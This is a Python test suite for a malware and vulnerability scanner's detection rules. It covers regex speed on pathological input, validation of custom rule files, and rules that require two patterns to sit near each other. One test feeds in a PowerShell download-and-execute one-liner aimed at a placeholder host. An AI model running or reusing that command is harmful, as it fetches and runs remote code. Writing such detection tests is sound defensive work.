"""Every built-in rule must match its own hit examples, ignore its miss examples, and never run slowly."""
import json
import tempfile
import time
import unittest
from pathlib import Path

from harvest import rules
from harvest.rulebook import BUILTIN, MALWARE, VULNERABILITY

ODD_INPUTS = [b"a" * 300_000, b"A" * 100_000 + b"!", b"(" * 50_000, b" " * 300_000 + b"x", b"ab" * 100_000, b"a " * 100_000,
              b"/" * 100_000, b"0," * 100_000, b"\\" * 100_000, b'"' * 100_000, b"\n" * 100_000, b"=" * 100_000,
              b"select " * 20_000, b"powershell " * 20_000, b"Math.random()" * 5_000, b"String.fromCharCode(" + b"1," * 50_000]


class Builtin(unittest.TestCase):
    def test_ids_unique_and_formatted(self):
        ids = [r.id for r in BUILTIN]
        self.assertEqual(len(ids), len(set(ids)))
        for r in BUILTIN:
            self.assertRegex(r.id, rules.ID_FORMAT, r.id)

    def test_examples(self):
        for r in BUILTIN:
            self.assertTrue(r.hit and r.miss, f"{r.id} needs examples")
            for text in r.hit:
                self.assertTrue(all(p.search(text.encode()) for p in r.patterns), f"{r.id} should match {text!r}")
            for text in r.miss:
                self.assertFalse(all(p.search(text.encode()) for p in r.patterns), f"{r.id} should not match {text!r}")

    def test_malware_rules_have_weight_and_tag(self):
        for r in MALWARE:
            self.assertTrue(0 < r.weight <= 95 and r.tags, r.id)

    def test_no_pattern_is_slow_on_odd_input(self):
        for r in BUILTIN:
            for pattern in r.patterns:
                for data in ODD_INPUTS:
                    started = time.perf_counter()
                    pattern.search(data)
                    self.assertLess(time.perf_counter() - started, 1.0, f"{r.id} is slow on {data[:12]!r}")

    def test_one_pattern_rule_marks_every_match_and_caps(self):
        r = next(x for x in VULNERABILITY if x.id == "crypto.private-key")
        hits = rules.run([r], b"-----BEGIN PRIVATE KEY-----\n" * 500)
        self.assertEqual(len(hits), rules.MAX_HITS_PER_RULE)

    def test_comments_do_not_trigger_but_strings_do(self):
        js = b"// createHash('md5') was removed\nconst u = 'http://x'; crypto.createHash('sha1');\n/* createHash('md5') */\n"
        found = rules.run(VULNERABILITY, rules.mask_comments(js, ".js"), ".js", "text")
        self.assertEqual([f.rule for f in found], ["crypto.sha1"])
        self.assertEqual(len(rules.mask_comments(js, ".js")), len(js))


class Custom(unittest.TestCase):
    GOOD = {"id": "malware.test-rule", "label": "SUSPICIOUS", "advice": "Does something worth a look",
            "all_of": ["EvilStringOne", "EvilStringTwo"], "weight": 40, "hit": ["EvilStringOne EvilStringTwo"], "miss": ["EvilStringOne"]}

    def test_accepts_good_rule(self):
        self.assertEqual(rules.check_rule_dict(self.GOOD), [])

    def test_rejects_bad_rules(self):
        bad = {
            "id too long": {**self.GOOD, "id": "x" * 80},
            "path in id": {**self.GOOD, "id": "../evil"},
            "KNOWN MALWARE label": {**self.GOOD, "label": "KNOWN MALWARE"},
            "weight too high": {**self.GOOD, "weight": 99},
            "empty match": {**self.GOOD, "all_of": ["(?:x)*"]},
            "nested repeat": {**self.GOOD, "all_of": ["(a+)+b$xxxxx"]},
            "no compile": {**self.GOOD, "all_of": ["(unclosed"]},
            "too short": {**self.GOOD, "all_of": ["ab"]},
            "no examples": {k: v for k, v in self.GOOD.items() if k != "hit"},
            "not a dict": [],
        }
        for name, item in bad.items():
            self.assertTrue(rules.check_rule_dict(item), name)

    def test_load_approved_skips_and_names_bad_files(self):
        with tempfile.TemporaryDirectory() as folder:
            Path(folder, "good.json").write_text(json.dumps(self.GOOD))
            Path(folder, "broken.json").write_text("{not json")
            Path(folder, "bad.json").write_text(json.dumps({**self.GOOD, "label": "NOPE"}))
            loaded, notes = rules.load_approved(folder)
            self.assertEqual([r.id for r in loaded], ["malware.test-rule"])
            self.assertEqual(len(notes), 2)
            self.assertTrue(all("ignored" in n for n in notes))
        self.assertEqual(rules.load_approved("no-such-folder"), ([], []))


class BadRuleFiles(unittest.TestCase):
    def item(self, **changes):
        return {"id": "malware.test-rule", "label": "SUSPICIOUS", "advice": "A long enough piece of advice",
                "all_of": ["abc[0-9]{3}x"], "weight": 10, "hit": ["abc123x"], "miss": ["nothing"], **changes}

    def test_patterns_the_regex_engine_refuses_are_problems_not_crashes(self):
        for pattern in ("a{99999999999}", "a{1,99999999999}", "(" * 300 + "abc" + ")" * 300, "(?<=a+)bcdef"):
            self.assertTrue(rules.check_rule_dict(self.item(all_of=[pattern])), pattern)

    def test_ids_that_are_windows_device_names_are_refused(self):
        for bad in ("con", "nul.x", "aux.rule", "com1", "lpt9.x"):
            self.assertTrue(rules.check_rule_dict(self.item(id=bad)), bad)
        self.assertEqual(rules.check_rule_dict(self.item(id="console.x")), [])

    def test_a_broken_rule_file_is_named_and_the_rest_still_load(self):
        with tempfile.TemporaryDirectory() as folder:
            (Path(folder) / "a.json").write_text(json.dumps(self.item(all_of=["a{99999999999}"])))
            (Path(folder) / "b.json").write_text("{not json")
            (Path(folder) / "c.json").write_text(json.dumps(self.item()))
            loaded, notes = rules.load_approved(folder)
        self.assertEqual([r.id for r in loaded], ["malware.test-rule"])
        self.assertEqual(len(notes), 2)

    def test_data_goes_beside_the_source_or_the_user_never_the_python_folder(self):
        import os
        from unittest import mock
        with mock.patch.dict(os.environ, {"HARVEST_HOME": "/somewhere/else"}):
            self.assertEqual(str(rules.data_home()).replace("\\", "/"), "/somewhere/else")
        with mock.patch.dict(os.environ, {"APPDATA": "/appdata"}, clear=True), \
                mock.patch.object(rules, "__file__", "/usr/lib/python3/site-packages/harvest/rules.py"):
            self.assertEqual(str(rules.data_home()).replace("\\", "/"), "/appdata/harvest")


class Nearness(unittest.TestCase):
    pair = rules.rule("test.pair", "SUSPICIOUS", "two halves of one behaviour", "alpha", "omega", near=50, hit=["alpha omega"], miss=["alpha"])

    def fires(self, data):
        return bool(rules.run([self.pair], data))

    def test_halves_must_be_close(self):
        self.assertTrue(self.fires(b"alpha omega"))
        self.assertTrue(self.fires(b"omega alpha"))
        self.assertFalse(self.fires(b"alpha" + b" " * 500 + b"omega"))

    def test_a_far_decoy_does_not_hide_a_close_pair(self):
        self.assertTrue(self.fires(b"omega" + b" " * 500 + b"alpha omega"))

    def test_common_words_far_apart_in_a_big_program_are_not_a_download_and_run(self):
        strings = b"x\n" * 3000
        data = b"%s completion powershell | Out-String | Invoke-Expression\n" + strings + b"DownloadFile\n"
        self.assertEqual(rules.run(BUILTIN, data % b"git"), [])
        together = b"IEX (New-Object Net.WebClient).DownloadString('http://x/y')"
        self.assertIn("malware.ps-download-exec", [f.rule for f in rules.run(BUILTIN, together)])


if __name__ == "__main__":
    unittest.main()
